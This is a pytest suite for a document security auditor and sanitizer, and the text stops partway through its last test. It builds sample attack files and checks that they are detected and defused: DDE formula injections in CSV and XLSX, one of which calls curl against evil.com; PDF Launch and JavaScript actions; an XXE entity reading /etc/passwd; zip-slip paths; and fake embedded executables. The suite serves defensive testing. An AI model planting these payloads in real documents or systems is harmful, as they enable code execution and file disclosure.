# -*- coding: utf-8 -*-
"""
tests/test_document_security.py — Enterprise Document Security & Sanitizer Test Suite.
Validates Cloudflare-seeded defensive security audit standards (ERR_SEC_001–005).
"""

from __future__ import annotations

import csv
import io
import json
import os
import tempfile
import zipfile
import xml.etree.ElementTree as ET
import pytest

from core.security.document_auditor import DocumentSecurityAuditor, SecurityAuditReport
from core.security.sanitizer import DocumentSanitizer
from tools.unified_qa_diagnostic import DocumentSecurityDiagnosticEngine, run_pipeline
from server.mcp_server import handle_rpc_request


class TestDocumentSecuritySuite:
    """Enterprise test suite verifying Cloudflare security audit standards."""

    # -------------------------------------------------------------------------
    # 1. ERR_SEC_001: Macro & Malicious Execution
    # -------------------------------------------------------------------------
    def test_01_macro_stream_detection(self, tmp_path):
        """Verifies detection of vbaProject.bin in OpenXML documents."""
        doc_path = str(tmp_path / "malicious_macro.docm")
        with zipfile.ZipFile(doc_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("word/document.xml", "<w:document></w:document>")
            zf.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1dummy vba stream")

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(doc_path)
        assert not report.is_clean
        codes = [f["invariant_code"] for f in report.findings["confirmed"]]
        assert "ERR_SEC_001" in codes
        assert any("vbaProject.bin" in f["location"] for f in report.findings["confirmed"])

    def test_02_pdf_launch_action_detection(self, tmp_path):
        """Verifies detection of PDF /Launch and /JavaScript actions."""
        pdf_path = str(tmp_path / "malicious.pdf")
        with open(pdf_path, "wb") as f:
            f.write(b"%PDF-1.4\n1 0 obj\n<< /Type /Action /S /Launch /F (calc.exe) >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF")

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(pdf_path)
        codes = [f["invariant_code"] for f in report.findings["confirmed"]]
        assert "ERR_SEC_001" in codes

    # -------------------------------------------------------------------------
    # 2. ERR_SEC_002: Formula / DDE Injection & Sanitization
    # -------------------------------------------------------------------------
    def test_03_csv_formula_injection_detection(self, tmp_path):
        """Verifies detection of formula injection patterns in CSV files."""
        csv_path = str(tmp_path / "payload.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["ID", "Name", "Payload"])
            writer.writerow(["1", "Benign", "Normal User"])
            writer.writerow(["2", "Attacker", "=cmd|' /C calc'!A1"])
            writer.writerow(["3", "PowerShell", "+powershell|' -c calc'!A1"])
            writer.writerow(["4", "Mshta", "@mshta|'javascript:alert(1)'!A1"])

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(csv_path)
        assert not report.is_clean
        confirmed = report.findings["confirmed"]
        assert len(confirmed) >= 1
        assert "dangerous cell(s)" in confirmed[0]["evidence"]
        assert all(f["invariant_code"] == "ERR_SEC_002" for f in confirmed)

    def test_04_csv_formula_defusing_sanitizer(self, tmp_path):
        """Verifies non-destructive defusing by prepending single quote without data loss."""
        csv_path = str(tmp_path / "input.csv")
        out_path = str(tmp_path / "input_sanitized.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["Name", "Code"])
            writer.writerow(["Alice", "=cmd|' /C calc'!A1"])
            writer.writerow(["Bob", "@curl|http://evil.com!A1"])

        sanitizer = DocumentSanitizer()
        res = sanitizer.sanitize(csv_path, output_path=out_path)
        assert res["success"]
        assert res["metrics"]["defused_formulas"] >= 2

        with open(out_path, "r", encoding="utf-8") as f:
            reader = list(csv.reader(f))
            assert reader[1][1].startswith("'=")
            assert "calc" in reader[1][1]
            assert reader[2][1].startswith("'@")

    def test_05_excel_formula_injection_detection_and_repair(self, tmp_path):
        """Verifies spreadsheet formula injection inside xl/worksheets/sheet1.xml."""
        xlsx_path = str(tmp_path / "sheet_payload.xlsx")
        sheet_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">\n'
            '  <sheetData>\n'
            '    <row r="1"><c r="A1" t="s"><v>Header</v></c></row>\n'
            '    <row r="2"><c r="A2"><f>cmd|\' /C calc\'!A1</f><v>0</v></c></row>\n'
            '  </sheetData>\n'
            '</worksheet>'
        )
        with zipfile.ZipFile(xlsx_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("xl/worksheets/sheet1.xml", sheet_xml)

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(xlsx_path)
        assert not report.is_clean
        assert any(f["invariant_code"] == "ERR_SEC_002" for f in report.findings["confirmed"])

        # Sanitize and verify defused formula
        san_path = str(tmp_path / "sheet_sanitized.xlsx")
        sanitizer = DocumentSanitizer()
        res = sanitizer.sanitize(xlsx_path, output_path=san_path)
        assert res["success"]

        with zipfile.ZipFile(san_path, "r") as zf:
            repaired_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            assert "'cmd|" in repaired_xml

    # -------------------------------------------------------------------------
    # 3. ERR_SEC_003: Dangerous OLE Packages & Binary Embeddings
    # -------------------------------------------------------------------------
    def test_06_embedded_pe_executable_detection(self, tmp_path):
        """Verifies detection of embedded Windows executables (MZ header) in OLE objects."""
        doc_path = str(tmp_path / "ole_trojan.docx")
        pe_content = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 100
        with zipfile.ZipFile(doc_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("word/document.xml", "<w:document></w:document>")
            zf.writestr("word/embeddings/oleObject1.bin", pe_content)

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(doc_path)
        assert not report.is_clean
        codes = [f["invariant_code"] for f in report.findings["confirmed"]]
        assert "ERR_SEC_003" in codes
        assert any(f["severity"] == "CRITICAL" for f in report.findings["confirmed"])

    # -------------------------------------------------------------------------
    # 4. ERR_SEC_004: Hidden PII & Metadata Leakage & VeryHidden Sheets
    # -------------------------------------------------------------------------
    def test_07_pii_metadata_scrubbing(self, tmp_path):
        """Verifies detection and scrubbing of author metadata in docProps/core.xml."""
        doc_path = str(tmp_path / "confidential.docx")
        core_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            'xmlns:dc="http://purl.org/dc/elements/1.1/">\n'
            '  <dc:creator>John Doe (Senior Architect)</dc:creator>\n'
            '  <cp:lastModifiedBy>Jane Smith</cp:lastModifiedBy>\n'
            '</cp:coreProperties>'
        )
        with zipfile.ZipFile(doc_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("word/document.xml", "<w:document></w:document>")
            zf.writestr("docProps/core.xml", core_xml)

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(doc_path)
        pii_findings = [f for f in report.findings["confirmed"] if f["invariant_code"] == "ERR_SEC_004"]
        assert len(pii_findings) >= 1

        san_path = str(tmp_path / "scrubbed.docx")
        sanitizer = DocumentSanitizer()
        res = sanitizer.sanitize(doc_path, output_path=san_path, strip_metadata=True)
        assert res["success"]

        with zipfile.ZipFile(san_path, "r") as zf:
            clean_xml = zf.read("docProps/core.xml").decode("utf-8")
            assert "John Doe" not in clean_xml
            assert "Jane Smith" not in clean_xml

    def test_08_veryhidden_worksheet_detection_and_restore(self, tmp_path):
        """Verifies detection of state='veryHidden' sheets and restoring visibility."""
        xlsx_path = str(tmp_path / "stealth.xlsx")
        wb_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">\n'
            '  <sheets>\n'
            '    <sheet name="VisibleSheet" sheetId="1" r:id="rId1"/>\n'
            '    <sheet name="SecretSalaries" sheetId="2" state="veryHidden" r:id="rId2"/>\n'
            '  </sheets>\n'
            '</workbook>'
        )
        with zipfile.ZipFile(xlsx_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("xl/workbook.xml", wb_xml)
            zf.writestr("xl/worksheets/sheet1.xml", "<worksheet></worksheet>")
            zf.writestr("xl/worksheets/sheet2.xml", "<worksheet></worksheet>")

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(xlsx_path)
        assert any(f["invariant_code"] == "ERR_SEC_004" and "veryhidden" in (f["title"] + " " + f["evidence"]).lower() for f in report.findings["confirmed"])

        san_path = str(tmp_path / "stealth_restored.xlsx")
        sanitizer = DocumentSanitizer()
        res = sanitizer.sanitize(xlsx_path, output_path=san_path, unhide_sheets=True)
        assert res["success"]
        assert res["metrics"]["unhidden_sheets"] >= 1

        with zipfile.ZipFile(san_path, "r") as zf:
            restored_xml = zf.read("xl/workbook.xml").decode("utf-8")
            assert "veryHidden" not in restored_xml

    # -------------------------------------------------------------------------
    # 5. ERR_SEC_005: Safe XML Parsing & Zip Slip Traversal
    # -------------------------------------------------------------------------
    def test_09_zip_slip_traversal_detection(self, tmp_path):
        """Verifies detection of path traversal '../' inside archive member names."""
        doc_path = str(tmp_path / "zip_slip.docx")
        with zipfile.ZipFile(doc_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("word/../../evil.sh", b"#!/bin/bash\necho evil\n")

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(doc_path)
        assert any(f["invariant_code"] == "ERR_SEC_005" for f in report.findings["confirmed"])

    def test_10_xxe_dtd_entity_detection(self, tmp_path):
        """Verifies detection of XML External Entity (XXE) and external DTD declarations."""
        xml_path = str(tmp_path / "xxe_doc.xml")
        payload = (
            '<?xml version="1.0"?>\n'
            '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
            '<foo>&xxe;</foo>'
        )
        with open(xml_path, "w", encoding="utf-8") as f:
            f.write(payload)

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(xml_path)
        assert any(f["invariant_code"] == "ERR_SEC_005" for f in report.findings["confirmed"])

    # -------------------------------------------------------------------------
    # 6. Quality Gate 13 & Diagnostic Engine Integration
    # -------------------------------------------------------------------------
    def test_11_gate_13_diagnostic_engine_integration(self, tmp_path):
        """Verifies DocumentSecurityDiagnosticEngine returns DiagnosticIssue format."""
        csv_path = str(tmp_path / "test_diag.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            f.write("A,B\n1,=cmd|' /C calc'!A1\n")

        issues, metrics = DocumentSecurityDiagnosticEngine.diagnose(csv_path)
        assert len(issues) >= 1
        issue = issues[0]
        assert issue.domain == "SECURITY"
        assert issue.code == "ERR_SEC_002"
        assert issue.severity == "CRITICAL"
        assert issue.fixable

        # Test repair via Gate 13
        repaired_path = str(tmp_path / "test_diag_fixed.csv")
        ok, actions = DocumentSecurityDiagnosticEngine.repair(csv_path, repaired_path)
        assert ok
        assert len(actions) >= 1

    def test_12_run_pipeline_cli_security_flag(self, tmp_path):
        """Verifies unified QA diagnostic pipeline CLI flag --security and --sanitize."""
        csv_path = str(tmp_path / "cli_test.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            f.write("A,B\n1,=powershell|' -c calc'!A1\n")

        # Exit code should be 2 because CRITICAL security issue was detected
        exit_code = run_pipeline(["--file", csv_path, "--security", "--format", "json"])
        assert exit_code == 2

    # -------------------------------------------------------------------------
    # 7. MCP Server Tool #23 (doc_security_audit)
    # -------------------------------------------------------------------------
    def test_13_mcp_tool_security_audit_clean_file(self, tmp_path):
        """Verifies doc_security_audit MCP tool reports clean on benign file."""
        csv_path = str(tmp_path / "clean.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            f.write("ID,Name,Role\n1,Alice,Developer\n2,Bob,Reviewer\n")

        req = {
            "jsonrpc": "2.0",
            "id": 201,
            "method": "tools/call",
            "params": {
                "name": "doc_security_audit",
                "arguments": {
                    "file_path": csv_path,
                    "sanitize": False
                }
            }
        }
        res = handle_rpc_request(req)
        assert res is not None
        assert not res["result"]["isError"]
        data = json.loads(res["result"]["content"][0]["text"])
        assert data["success"]
        assert data["is_clean"]
        assert data["critical_count"] == 0

    def test_14_mcp_tool_security_audit_and_sanitize(self, tmp_path):
        """Verifies doc_security_audit MCP tool successfully sanitizes threats."""
        csv_path = str(tmp_path / "threat.csv")
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            f.write("A,B\n1,=cmd|' /C calc'!A1\n")

        san_target = str(tmp_path / "threat_cleaned.csv")
        req = {
            "jsonrpc": "2.0",
            "id": 202,
            "method": "tools/call",
            "params": {
                "name": "doc_security_audit",
                "arguments": {
                    "file_path": csv_path,
                    "sanitize": True,
                    "output_path": san_target
                }
            }
        }
        res = handle_rpc_request(req)
        assert res is not None
        data = json.loads(res["result"]["content"][0]["text"])
        assert data["success"]
        assert not data["is_clean"]
        assert data["critical_count"] >= 1
        assert "sanitization" in data
        assert os.path.exists(san_target)

    # -------------------------------------------------------------------------
    # 8. Clean Benign Document Verification
    # -------------------------------------------------------------------------
    def test_15_clean_openxml_document_passes_audit(self, tmp_path):
        """Verifies standard benign DOCX without threats passes 100% clean."""
        doc_path = str(tmp_path / "benign.docx")
        with zipfile.ZipFile(doc_path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types></Types>")
            zf.writestr("word/document.xml", "<w:document><w:body><w:p><w:r><w:t>Hello World</w:t></w:r></w:p></w:body></w:document>")

        auditor = DocumentSecurityAuditor()
        report = auditor.audit_file(doc_path)
        assert report.is_clean
        assert report.critical_count == 0
        assert report.warning_count == 0
        assert len(report.findings["confirmed"]) == 0

    def test_16_pkcs7_verify_never_accepts_cert_load_as_verified(self, tmp_path):
        """Verifies converter-2-1: PKCS#7 verification fails closed when crypto verifier is unavailable or errors."""
        import sys
        import types
        from unittest.mock import patch
        import pymupdf as fitz
        from core.converter.pdf_toolkit import crypto_sign_pdf, verify_pdf_crypto_signature

        pdf_src = tmp_path / "doc.pdf"
        doc = fitz.open()
        page = doc.new_page()
        page.insert_text((72, 72), "Signed contract")
        doc.save(str(pdf_src))
        doc.close()

        signed_pdf = tmp_path / "doc_signed.pdf"
        fake_meta = {
            "thumbprint": "AABBCCDDEEFF00112233445566778899AABBCCDD",
            "subject": "Test Signer",
            "issuer": "Test CA",
            "serial": "123456",
            "has_private_key": True,
        }
        fake_der = b"\x30\x82\x00\x20" + (b"\xAB" * 32)
        fake_hex = fake_der.hex().upper().ljust(32768, "0")

        with patch("core.security.win_cert_signer.inspect_windows_cert_metadata", return_value=fake_meta), patch(
            "core.security.win_cert_signer.sign_pdf_digest_windows_store",
            return_value=(fake_hex, fake_meta["subject"], fake_meta["serial"]),
        ):
            crypto_sign_pdf(str(pdf_src), str(signed_pdf), cert_thumbprint=fake_meta["thumbprint"])

        fake_pkcs7 = types.SimpleNamespace(load_der_pkcs7_certificates=lambda _b: [object()])
        fake_ser = types.SimpleNamespace(pkcs7=fake_pkcs7)
        fake_prim = types.SimpleNamespace(serialization=fake_ser)
        fake_hazmat = types.SimpleNamespace(primitives=fake_prim)
        fake_crypto = types.SimpleNamespace(hazmat=fake_hazmat)

        with patch.dict(sys.modules, {
            "cryptography": fake_crypto,
            "cryptography.hazmat": fake_hazmat,
            "cryptography.hazmat.primitives": fake_prim,
            "cryptography.hazmat.primitives.serialization": fake_ser,
        }):
            with patch(
                "core.security.win_cert_signer.verify_pkcs7_detached_windows",
                return_value={"supported": False, "integrity_verified": False},
            ):
                ver_unavail = verify_pdf_crypto_signature(str(signed_pdf))
            assert ver_unavail["integrity_verified"] is False
            assert ver_unavail["signatures"][0]["verification_mode"] == "pkcs7_crypto_verification_unavailable"

            with patch(
                "core.security.win_cert_signer.verify_pkcs7_detached_windows",
                side_effect=RuntimeError("cryptoapi failure"),
            ):
                ver_err = verify_pdf_crypto_signature(str(signed_pdf))
            assert ver_err["integrity_verified"] is False
            assert ver_err["signatures"][0]["verification_mode"] == "pkcs7_win_cryptoapi_error"

    def test_17_pdf_deep_cdr_disarms_launch_js_and_inline_actions(self, tmp_path):
        """Verifies security-1: PDF Deep CDR disarms /S /Launch, /S /JavaScript, inline /A, and attachments."""
        import pymupdf as fitz

        mal_pdf = tmp_path / "active_triggers.pdf"
        clean_pdf = tmp_path / "active_triggers_clean.pdf"

        doc = fitz.open()
        page = doc.new_page()
        page.insert_text((72, 72), "PDF with malicious actions and benign URI link")
        page.insert_link({"kind": fitz.LINK_URI, "from": fitz.Rect(72, 90, 200, 110), "uri": "https://example.com"})

        x_indirect_action = doc.get_new_xref()
        doc.update_object(x_indirect_action, "<< /Type /Action /S /Launch /F (calc.exe) >>")
        x_inline_annot = doc.get_new_xref()
        doc.update_object(
            x_inline_annot,
            "<< /Type /Annot /Subtype /Link /Rect [72 120 200 140] /A << /S /Launch /F (cmd.exe) >> >>",
        )
        x_indirect_annot = doc.get_new_xref()
        doc.update_object(
            x_indirect_annot,
            f"<< /Type /Annot /Subtype /Link /Rect [72 150 200 170] /A {x_indirect_action} 0 R >>",
        )

        page_xref = page.xref
        annots_t, annots_v = doc.xref_get_key(page_xref, "Annots")
        assert annots_t == "array"
        inner_annots = annots_v.strip()[1:-1].strip()
        doc.xref_set_key(
            page_xref,
            "Annots",
            f"[{inner_annots} {x_inline_annot} 0 R {x_indirect_annot} 0 R]",
        )

        cat = doc.pdf_catalog()
        doc.xref_set_key(cat, "OpenAction", "<< /S /JavaScript /JS (app.alert(1)) >>")
        doc.embfile_add("evil_payload.txt", b"payload")
        doc.save(str(mal_pdf))
        doc.close()

        res = DocumentSanitizer().sanitize(str(mal_pdf), output_path=str(clean_pdf), deep_cdr=True)
        assert res["success"] is True
        assert res["metrics"]["disarmed_pdf_objects"] > 0

        raw_clean = clean_pdf.read_bytes()
        assert b"/Launch" not in raw_clean
        assert b"/JavaScript" not in raw_clean
        assert b"/EmbeddedFiles" not in raw_clean
        assert b"calc.exe" not in raw_clean
        assert b"cmd.exe" not in raw_clean
        assert b"https://example.com" in raw_clean

        audit = DocumentSecurityAuditor().audit_file(str(clean_pdf))
        assert audit.is_clean is True
        assert audit.critical_count == 0

    def test_18_pkcs11_library_allowlist_and_route_guard(self, tmp_path, monkeypatch):
        """Verifies server-2-1: unallowlisted, UNC, and uploaded pkcs11_library paths are rejected."""
        import sys
        from unittest.mock import patch
        import pymupdf as fitz
        from server.routes.base import get_upload_dir, resolve_allowed_pkcs11_library
        from server.routes.pdf_routes import handle_pdf_crypto_sign
        from server.mcp.tools_pdf import execute_pdf_crypto_sign_and_pdfa

        ext = ".dll" if sys.platform == "win32" else ".so"
        monkeypatch.delenv("ANTIGRAVITY_PKCS11_ALLOWLIST", raising=False)

        with pytest.raises(ValueError):
            resolve_allowed_pkcs11_library(f"\\\\attacker\\share\\evil{ext}")
        with pytest.raises(ValueError):
            resolve_allowed_pkcs11_library(f"..\\evil{ext}")
        with pytest.raises(ValueError):
            resolve_allowed_pkcs11_library("not_a_library.txt")

        temp_lib = tmp_path / f"untrusted{ext}"
        temp_lib.write_bytes(b"MZ_TEST")
        with pytest.raises(ValueError):
            resolve_allowed_pkcs11_library(str(temp_lib))

        upload_lib = os.path.join(get_upload_dir(), f"__test_upload_pkcs11{ext}")
        try:
            with open(upload_lib, "wb") as f:
                f.write(b"MZ_TEST")
            monkeypatch.setenv("ANTIGRAVITY_PKCS11_ALLOWLIST", upload_lib)
            with pytest.raises(ValueError):
                resolve_allowed_pkcs11_library(upload_lib)
        finally:
            if os.path.exists(upload_lib):
                os.remove(upload_lib)

        monkeypatch.setenv("ANTIGRAVITY_PKCS11_ALLOWLIST", str(temp_lib))
        assert resolve_allowed_pkcs11_library(str(temp_lib)) == os.path.realpath(str(temp_lib))

        monkeypatch.delenv("ANTIGRAVITY_PKCS11_ALLOWLIST", raising=False)
        pdf_src = tmp_path / "sign_req.pdf"
        doc = fitz.open()
        doc.new_page().insert_text((72, 72), "Route guard test")
        doc.save(str(pdf_src))
        doc.close()

        captured = {}

        class _FakeHandler:
            def _read_body_json(self):
                return {"input_path": str(pdf_src), "pkcs11_library": str(temp_lib), "pkcs11_pin": "1234"}

            def _send_json(self, data, status=200):
                captured["status"] = status
                captured["data"] = data

        with patch("core.converter.pdf_toolkit.crypto_sign_pdf") as mock_sign:
            handle_pdf_crypto_sign(_FakeHandler())
        mock_sign.assert_not_called()
        assert captured["status"] == 400
        assert captured["data"]["success"] is False

        with patch("core.converter.pdf_toolkit.crypto_sign_pdf") as mock_sign_mcp:
            with pytest.raises(ValueError):
                execute_pdf_crypto_sign_and_pdfa({
                    "file_path": str(pdf_src),
                    "mode": "crypto_sign",
                    "pkcs11_library": str(temp_lib),
                    "pkcs11_pin": "1234",
                })
        mock_sign_mcp.assert_not_called()

    def test_19_cdr_basename_collision_ole_xxe_zipslip_inplace_and_reaudit(self, tmp_path):
        """Verifies security-2, security-5, security-8, security-9, security-11, and security-12."""
        xlsx_path = tmp_path / "complex_threat.xlsm"
        ct_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<!DOCTYPE Types [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">\n'
            '  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>\n'
            '  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>\n'
            '  <Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>\n'
            '</Types>'
        )
        wb_rels = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">\n'
            '  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>\n'
            '  <Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="macrosheets/sheet1.xml"/>\n'
            '  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/dropper.bat"/>\n'
            '</Relationships>'
        )
        sheet1_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">\n'
            '  <sheetData><row r="1"><c r="A1"><f>cmd|\' /C calc\'!A1</f><v>0</v></c></row></sheetData>\n'
            '</worksheet>'
        )
        core_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            'xmlns:dc="http://purl.org/dc/elements/1.1/">\n'
            '  <dc:creator>Sensitive Author</dc:creator>\n'
            '</cp:coreProperties>'
        )
        pe_late = (b"\x00" * 700) + b"MZ\x90\x00This program cannot be run in DOS mode"
        with zipfile.ZipFile(xlsx_path, "w") as zf:
            zf.writestr("[Content_Types].xml", ct_xml)
            zf.writestr("xl/_rels/workbook.xml.rels", wb_rels)
            zf.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="S1" sheetId="1"/></sheets></workbook>')
            zf.writestr("xl/worksheets/sheet1.xml", sheet1_xml)
            zf.writestr("xl/macrosheets/sheet1.xml", "<macrosheet/>")
            zf.writestr("xl/vbaProjectSignature.bin", b"SIG")
            zf.writestr("xl/activeX/activeX1.xml", "<ax/>")
            zf.writestr("xl/embeddings/dropper.bat", b"@echo off\ncalc.exe")
            zf.writestr("xl/embeddings/late_pe.bin", pe_late)
            zf.writestr("docProps/core.xml", core_xml)
            zf.writestr("C:evil.txt", b"drive-slip")

        # Audit catches Zip Slip (C:evil.txt), DTD/XXE, macrosheet, embeddings, and formula
        pre_report = DocumentSecurityAuditor().audit_file(str(xlsx_path))
        assert not pre_report.is_clean
        assert any("C:evil.txt" in f["location"] for f in pre_report.findings["confirmed"])
        assert any(f["invariant_code"] == "ERR_SEC_005" and "XXE" in f["title"] for f in pre_report.findings["confirmed"])

        # In-place sanitization (security-11)
        res = DocumentSanitizer().sanitize(str(xlsx_path), output_path=str(xlsx_path), deep_cdr=True, strip_metadata=True)
        assert res["success"] is True

        with zipfile.ZipFile(xlsx_path, "r") as zout:
            names = zout.namelist()
            assert "xl/worksheets/sheet1.xml" in names
            assert "xl/macrosheets/sheet1.xml" not in names
            assert "xl/vbaProjectSignature.bin" not in names
            assert "xl/activeX/activeX1.xml" not in names
            assert "xl/embeddings/dropper.bat" not in names
            assert "xl/embeddings/late_pe.bin" not in names
            assert "C:evil.txt" not in names

            out_ct = zout.read("[Content_Types].xml").decode("utf-8")
            assert "/xl/worksheets/sheet1.xml" in out_ct
            assert "/xl/macrosheets/sheet1.xml" not in out_ct
            assert "<!DOCTYPE" not in out_ct

            out_rels = zout.read("xl/_rels/workbook.xml.rels").decode("utf-8")
            assert "worksheets/sheet1.xml" in out_rels
            assert "macrosheets/sheet1.xml" not in out_rels
            assert "dropper.bat" not in out_rels

        # Re-audit sanitized file must pass clean (security-12)
        post_report = DocumentSecurityAuditor().audit_file(str(xlsx_path))
        assert post_report.is_clean is True, post_report.findings["confirmed"]

    def test_20_pdf_js_delimiter_objstm_and_multiline_formula_audit(self, tmp_path):
        """Verifies security-3 (/JS without space + compressed /ObjStm) and security-14 (multiline formula)."""
        import pymupdf as fitz

        pdf_path = tmp_path / "compressed_js.pdf"
        doc = fitz.open()
        doc.new_page().insert_text((72, 72), "ObjStm JS test")
        x_js = doc.get_new_xref()
        doc.update_object(x_js, "<< /Type /Action /S /JavaScript /JS(app.alert(1)) >>")
        cat = doc.pdf_catalog()
        doc.xref_set_key(cat, "OpenAction", f"{x_js} 0 R")
        doc.save(str(pdf_path), deflate=True, use_objstms=True)
        doc.close()

        rep_pdf = DocumentSecurityAuditor().audit_file(str(pdf_path))
        assert any(f["invariant_code"] == "ERR_SEC_001" for f in rep_pdf.findings["confirmed"])

        csv_path = tmp_path / "multiline.csv"
        with open(csv_path, "w", newline="", encoding="utf-8") as f:
            csv.writer(f).writerow(["=cmd\n|' /C calc'!A1"])
        rep_csv = DocumentSecurityAuditor().audit_file(str(csv_path))
        assert any(f["invariant_code"] == "ERR_SEC_002" for f in rep_csv.findings["confirmed"])

    def test_21_pii_redaction_xlsx_types_pptx_pdf_filter_and_clean_before_send(self, tmp_path):
        """Verifies security-4, security-6, and security-13."""
        import pymupdf as fitz
        from pptx import Presentation
        from core.security.clean_before_send import clean_before_send

        # 1. security-4: Excel numeric <v> gets t='str', t='s' shared-string index untouched
        xlsx_src = tmp_path / "pii_cells.xlsx"
        xlsx_out = tmp_path / "pii_cells_clean.xlsx"
        sheet_xml = (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">\n'
            '  <sheetData>\n'
            '    <row r="1">'
            '<c r="A1"><v>0912345678</v></c>'
            '<c r="B1" t="s"><v>0</v></c>'
            '</row>\n'
            '  </sheetData>\n'
            '</worksheet>'
        )
        with zipfile.ZipFile(xlsx_src, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("xl/worksheets/sheet1.xml", sheet_xml)
            zf.writestr("xl/sharedStrings.xml", '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>0912345678</t></si></sst>')

        DocumentSanitizer().sanitize(str(xlsx_src), output_path=str(xlsx_out), redact_pii=True)
        with zipfile.ZipFile(xlsx_out, "r") as zf:
            out_s = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            assert 't="str"' in out_s
            assert "[REDACTED_PHONE]" in out_s
            assert '<c r="B1" t="s"><v>0</v></c>' in out_s

        # 2. security-6: PPTX PII redaction via sanitizer / clean_before_send
        pptx_src = tmp_path / "deck.pptx"
        pptx_out = tmp_path / "deck_clean.pptx"
        prs = Presentation()
        slide = prs.slides.add_slide(prs.slide_layouts[6])
        tb = slide.shapes.add_textbox(0, 0, 5000000, 1000000)
        tb.text_frame.text = "Liên hệ CFO: cfo@company.vn - SĐT: 0912345678"
        prs.save(str(pptx_src))

        cb_pptx = clean_before_send(str(pptx_src), output_path=str(pptx_out), redact_pii=True)
        assert cb_pptx["success"] is True
        prs_clean = Presentation(str(pptx_out))
        slide_txt = "\n".join(s.text for s in prs_clean.slides[0].shapes if s.has_text_frame)
        assert "cfo@company.vn" not in slide_txt
        assert "0912345678" not in slide_txt
        assert "[REDACTED_EMAIL]" in slide_txt

        # 3. security-6 & security-13: PDF clean_before_send respects redact_pii, pii_types, and currency guard
        pdf_src = tmp_path / "pii_guard.pdf"
        pdf_out_filtered = tmp_path / "pii_filtered.pdf"
        pdf_out_cb = tmp_path / "pii_cb.pdf"
        doc = fitz.open()
        p = doc.new_page()
        p.insert_text((72, 72), "Lien he: 0912345678 email: ceo@corp.vn")
        p.insert_text((72, 100), "Doanh thu: 0912345678 VND")
        doc.save(str(pdf_src))
        doc.close()

        DocumentSanitizer().sanitize(str(pdf_src), output_path=str(pdf_out_filtered), redact_pii=True, pii_types=["email"])
        d_filt = fitz.open(str(pdf_out_filtered))
        txt_filt = d_filt[0].get_text()
        d_filt.close()
        assert "ceo@corp.vn" not in txt_filt
        assert "0912345678" in txt_filt  # phone excluded by pii_types=["email"]

        cb_pdf = clean_before_send(str(pdf_src), output_path=str(pdf_out_cb), redact_pii=True)
        assert cb_pdf["success"] is True
        d_cb = fitz.open(str(pdf_out_cb))
